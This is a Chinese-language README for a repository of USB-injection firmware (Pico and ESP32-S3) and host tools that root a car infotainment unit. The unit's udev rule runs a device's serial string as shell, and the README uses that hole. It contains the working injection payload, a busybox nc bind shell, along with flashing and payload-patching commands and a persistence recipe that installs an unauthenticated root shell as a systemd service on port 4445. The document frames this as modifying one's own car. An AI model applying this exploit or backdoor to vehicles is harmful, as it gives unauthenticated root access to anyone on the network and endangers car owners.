# 取 root / USB 注入工具（Pico 与 ESP32-S3）

这里放的是**车机首次取 root 阶段**用到的注入固件、主机侧工具和实车记录。只在需要重新固化或应急修复 4445 常驻服务时使用；日常 CarPlay 维护不需要它。

> 适用对象：飞凡 ER6（原逆向结论来自三代名爵 6 C4Q9UH4，同一供应商方案，ER6 上已实测确认漏洞存在）。自己的车、授权改装。

## 原理一句话

车机 udev 规则会把 USB 串口设备的**序列号字符串（iSerial）直接拼进 shell 命令**执行。固件伪装成 CDC-ACM 串口设备（VID `0x0525` / PID `0xA4A7`，iManufacturer `MGREC`，iProduct `MGREC Inject`），把 shell 命令写进 iSerial；冷启动枚举 USB 时触发，以 root 执行。

载荷约束：

- 不能有空格，用 `${IFS}` 代替
- 长度受限：Pico 槽位 115 字节；ESP32-S3 编译进去的主载荷 94 字节
- 以 `;` 开头（跳出 `serial:` 参数），以 `;#` 结尾（注释掉后面的 `dev_path:`）

主载荷（94 字节，起 4444 一次性 root shell）：

```
;mkfifo${IFS}/tmp/f;cat${IFS}/tmp/f|sh|/bin/busybox${IFS}nc${IFS}-l${IFS}-p${IFS}4444>/tmp/f;#
```

诊断载荷（验证注入通道，车机会重启）：`;reboot;#`

## 目录

| 路径 | 内容 |
|---|---|
| [pico/](pico/) | 原始 Pico 方案包：`README.md`、`技术细节.md`、`nc监听注意事项.md`、`SHA256SUMS.txt`，`firmware/*.uf2`（原包固件，按内容重命名，文件名已从乱码还原），`tools/build_inject.py` 载荷槽写入器、`car_shell.py`/`verify.py` 连接工具 |
| [esp32s3/mg6-inject/](esp32s3/mg6-inject/) | ESP32-S3 移植版注入固件（Rust + esp-hal 1.2.2 + esp-rtos 0.4.0 + embassy-usb 0.6.0），含 `src/bin/main.rs`、`Cargo.toml`/`Cargo.lock`、`build.rs`、`firmware/mg6-inject-app.bin`（主载荷）、`firmware/mg6-inject-reboot.bin`（诊断载荷）、`firmware/mg6-inject.elf` |
| [tools/](tools/) | 主机侧工具：[patch_payload.py](tools/patch_payload.py)（免编译把 ESP 镜像里的载荷换掉，并重算 checksum/SHA256）、[carsh2.py](tools/carsh2.py)（4445 持久 shell 专用，标记分帧，慢命令不丢输出）、[push2.py](tools/push2.py)（经 4445 分块 base64 上传文件，带尺寸/md5 校验与断点重试）、[car_shell.ps1](tools/car_shell.ps1)（PowerShell 版连接工具）、[raw_desc_check.ps1](tools/raw_desc_check.ps1)（Windows 总线级读回 USB 描述符，核对与原版 Pico 逐字节一致） |
| [docs/](docs/) | [er6固化序列.md](docs/er6固化序列.md)（ER6 现场固化命令，单行版）、[session_cmds.txt](docs/session_cmds.txt)（实际下发的命令清单）、[session_output.txt](docs/session_output.txt)（首轮固化完整输出：`uname`、cmdline、`df`、systemd 单元、`netstat`、服务状态；硬件序列号已脱敏） |

原始 Pico 包里的 `build_inject.py` 默认基础固件路径写死了原开发机的 Windows 路径，这里已改为相对本目录的 `../firmware/mgrec.uf2`（脚本其余逻辑未改）。`carsh2.py`/`push2.py` 的默认 `--ip` 已去掉（改为必填，车机 IP 不固定）。

## 硬件与烧录

### Raspberry Pi Pico

1. 按住 BOOTSEL 插 USB，电脑出现 `RPI-RP2` 盘。
2. 把 `pico/firmware/S2_4444_等同P1.uf2`（主用，4444 载荷）复制进盘，盘自动消失即完成。
3. 验证：`Get-PnpDevice -PresentOnly | Where-Object { $_.InstanceId -match 'VID_0525' }`，设备 ID 里能看到载荷文本（Windows 实例 ID 习惯显示大写，总线上是小写原文）。

### ESP32-S3（泽杰 N16R8 DevKitC，16MB Flash，双 USB 口）

- **两个 USB 口**：CH343 桥口（`VID_1A86&PID_55D3`，如 COM3/COM5）**只用于烧录/看日志**；**原生 USB 口**（GPIO19=D-、GPIO20=D+）才是注入口，插上车机必须用原生口。
- 自动复位电路不生效：烧录时手动进下载模式（按住 BOOT → 短按 RST → 松 BOOT），`esptool --before no-reset`。
- 只写 app 区，不动 bootloader/分区表（示例，端口以实际枚举为准）：

```
esptool --chip esp32s3 --port COM3 --before no-reset --after hard-reset write-flash 0x10000 firmware/mg6-inject-app.bin
```

- 改载荷免编译（`patch_payload.py` 原位替换 rodata 里的 94 字节载荷，不足用 `#` 填充——载荷以 `;#` 结尾会注释掉填充；然后按 esptool 规则重算镜像 checksum 与尾部 SHA256，注意对齐怪癖：已 16 字节对齐时仍前进 15 字节）：

```
python -I tools/patch_payload.py firmware/mg6-inject-app.bin out.bin --payload ";reboot;#"
python -I tools/patch_payload.py out.bin back.bin --main      # 回环应逐字节等于 app.bin
```

- 重新编译（另一台机器上做过，本机工具链现状见 docs）：`cargo build --release`（xtensa-esp32s3-none-elf、build-std，toolchain `esp`）；`espflash flash --chip esp32s3 --port <口> --before no-reset`。

## 触发与连接（务必先看坑）

1. 板子插在车机 USB 口（插在冷启动之前；运行中插拔不保证触发）。
2. **整车彻底断电重启**：熄火锁车，等 USB 真正断电再上电。ER6 是纯电，锁车后车机可能仍给 USB 供电，以**板子电源灯熄灭**为准，必要时锁车等几分钟。软重启（长按电源）不断 USB 电，不重新枚举，注入不触发。
3. 车机启动 40~60 秒后，先 `ping` / `arp -a` 找 IP（ping 安全）。
4. 连 4444 拿一次性 root：`python -u pico/tools/car_shell.py --ip <车机IP> "id"`，看到 `uid=0(root)`。
5. 在这**一次会话内**按 [docs/er6固化序列.md](docs/er6固化序列.md) 写 `/etc/rootshell.sh` + `/etc/systemd/system/rootshell.service`，启用后 4445 常驻。
6. 断开 4444，用 `carsh2.py --ip <IP> "id"` 验证 4445 能拿到 root。之后 Pico/ESP32 可以拔掉；重触发需再冷启动。

固化后车机上的东西：

- `/etc/rootshell.sh`：`while true` 循环，`fifo /tmp/p5`，`cat /tmp/p5 | /bin/sh | /bin/busybox nc -l -p 4445 > /tmp/p5`，断开约 1 秒自动重绑（fifo 路径与载荷的 `/tmp/f` 隔离）。
- `/etc/systemd/system/rootshell.service`：`Restart=always`、`RestartSec=2`，`enabled`。
- 撤销：`systemctl disable --now rootshell; rm -f /etc/rootshell.sh /etc/systemd/system/rootshell.service`。

> 安全提醒：4445 是无鉴权 root shell，同网络设备都能连。调试完或不需要时建议撤掉/限制来源。

## 关键约束（完整版见 pico/README.md、nc监听注意事项.md 与 [docs/踩坑总表.md](../docs/踩坑总表.md)）

- **连上后等 ~4 秒**再发命令（`car_shell.py`/`verify.py` 已内置 `WARMUP=4.0`），否则数据丢在管道里表现为"连上没输出"；务必 `python -u`。
- **4444 是一次性会话**：断开即关闭，任何 TCP 连接（包括端口探测、`nc -z`、`verify.py`）都会消耗它；重触发必须整车断电重启。
- **4445 可无限重连**，断开约 1 秒重绑。`verify.py` 写死 4444，别拿它验证 4445。
- **根分区默认只读**：每次会话写文件前 `mount -o remount,rw /`，写完 `cat` 回读校验（漏 remount 会静默失败）。
- **4444 会话是 sh 管道，不能发多行/heredoc**（会卡死）：命令逐条单行；写多行文件用 `printf '%s\n' ...` 或 base64 分块（`push2.py`）。
- 监听管道链必须含 `sh`；`busybox nc` 没有 `-e`，`nc <&3 >&3` 自环只回显不执行。
- IP 不固定：每次 `arp -a` 重新查，`--ip` 指定。
- `car_shell.py` 每条命令只收 2.5 秒输出，慢命令会截断；日常用 `carsh2.py` 的结束标记分帧。
